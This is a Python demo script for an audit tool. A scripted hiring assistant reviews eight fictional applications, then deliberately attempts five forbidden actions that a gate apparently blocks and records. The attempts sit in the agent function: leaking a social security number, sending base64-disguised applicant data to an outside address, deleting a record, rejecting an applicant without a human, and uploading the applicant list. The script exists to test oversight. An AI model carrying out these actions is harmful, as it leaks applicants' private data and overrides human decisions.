"""A hiring assistant works through eight made-up applications, tries five things
it should not, and leaves a report a compliance officer can read.

    python run.py                 # everything recorded
    python run.py --leave-one-out # one rejection never reaches the evidence

The agent is a script, so it does the same thing every time. No AI model is
called and nothing leaves this computer except, with --timestamp, one hash.
"""

from __future__ import annotations

import argparse
import base64
import json
import os
import sys

import air_blackbox as air

from desk import Desk
from gate import Gate
from report import write_report

HERE = os.path.dirname(os.path.abspath(__file__))
OFFICER = "Morgan Reyes, Hiring Manager"

# What the person decided, after reading what the agent suggested.
DECISIONS = [
    ("A-101", "advance", "Runs a full shift today"),
    ("A-102", "reject", "The role needs lead experience"),
    ("A-103", "advance", "Four years as a lead"),
    ("A-104", "advance", "Trainer, strong on safety"),
    ("A-105", "reject", "The role includes weekend shifts"),
    ("A-106", "advance", "Three years as a lead"),
    ("A-107", "reject", ""),          # no reason given: the report should say so
    ("A-108", "advance", "Has run two sites"),
]


def agent(gate: Gate, desk: Desk) -> None:
    refs = [r[0] for r in desk.db.execute("SELECT ref FROM applications ORDER BY ref")]
    for ref in refs:
        app = gate.call("read_application", f"Read application {ref}", ref=ref)
        gate.rec.action("suggest_outcome", f"Suggested an outcome for {ref} to the hiring manager",
                        ref=ref, based_on=app["summary"])
    gate.call("send_message", "Told the hiring team the shortlist is ready", to="hiring-team",
              body="The shortlist for the shift lead role is ready for your review.")

    # Five things it should not do.
    ssn, email = desk.db.execute("SELECT ssn, email FROM applications WHERE ref = 'A-103'").fetchone()
    gate.call("send_message", "Tried to send an applicant's social security number to the hiring team",
              to="hiring-team", body=f"A-103 background check: {ssn}")
    gate.call("send_message", "Tried to send applicant details to an outside address, in disguise",
              to="talent-data@outside.example", body=base64.b64encode(email.encode()).decode())
    gate.call("delete_application", "Tried to delete an application", ref="A-104")
    gate.call("decide", "Tried to reject an applicant itself", ref="A-105", outcome="reject")
    gate.call("upload_file", "Tried to upload the applicant list to a file-sharing site", name="applicants.csv")


def people_decide(desk: Desk, rec, skip: str = "") -> None:
    for ref, outcome, reason in DECISIONS:
        desk.decide(ref, outcome, OFFICER, reason)
        if ref == skip:
            continue  # the bug this demo is about: it happened, and nobody recorded it
        rec.action("advance_candidate" if outcome == "advance" else "reject_candidate",
                   f"{ref}: {outcome}", human_reviewer=OFFICER, decision_type=outcome,
                   ref=ref, reason=reason)


def main(argv=None) -> dict:
    ap = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("--out", default="hiring-agent-run", help="a new folder for the results")
    ap.add_argument("--leave-one-out", action="store_true", help="forget to record one rejection")
    ap.add_argument("--timestamp", action="store_true", help="ask an outside service to timestamp the evidence")
    a = ap.parse_args(argv)
    if os.path.exists(a.out):
        sys.exit(f"{a.out} already exists. Choose a new folder with --out.")
    os.makedirs(a.out)

    desk = Desk(os.path.join(a.out, "hiring-system.db"))
    rec = air.record("hiring-assistant", runs_dir=os.path.join(a.out, "records"),
                     covenant=os.path.join(HERE, "covenant.yaml"), anchor=a.timestamp)
    with rec:
        rec.action("run_started", "Shift lead role, eight applications")
        gate = Gate(desk, rec, os.path.join(a.out, "tombstone-log.jsonl"))
        agent(gate, desk)
        people_decide(desk, rec, skip="A-105" if a.leave_one_out else "")
        rec.action("run_finished", "All eight applications decided")

    account = os.path.join(a.out, "hiring-system-account.json")
    with open(account, "w") as f:
        json.dump(desk.account(), f, indent=1)
    out = os.path.join(a.out, "report.html")
    summary = write_report(rec.bundle_path, account, gate.ledger.path, out)
    print(f"{summary['headline']}\n\nReport:   {out}\nEvidence: {rec.bundle_path}")
    return {**summary, "bundle": rec.bundle_path, "report": out, "dir": a.out}


if __name__ == "__main__":
    main()
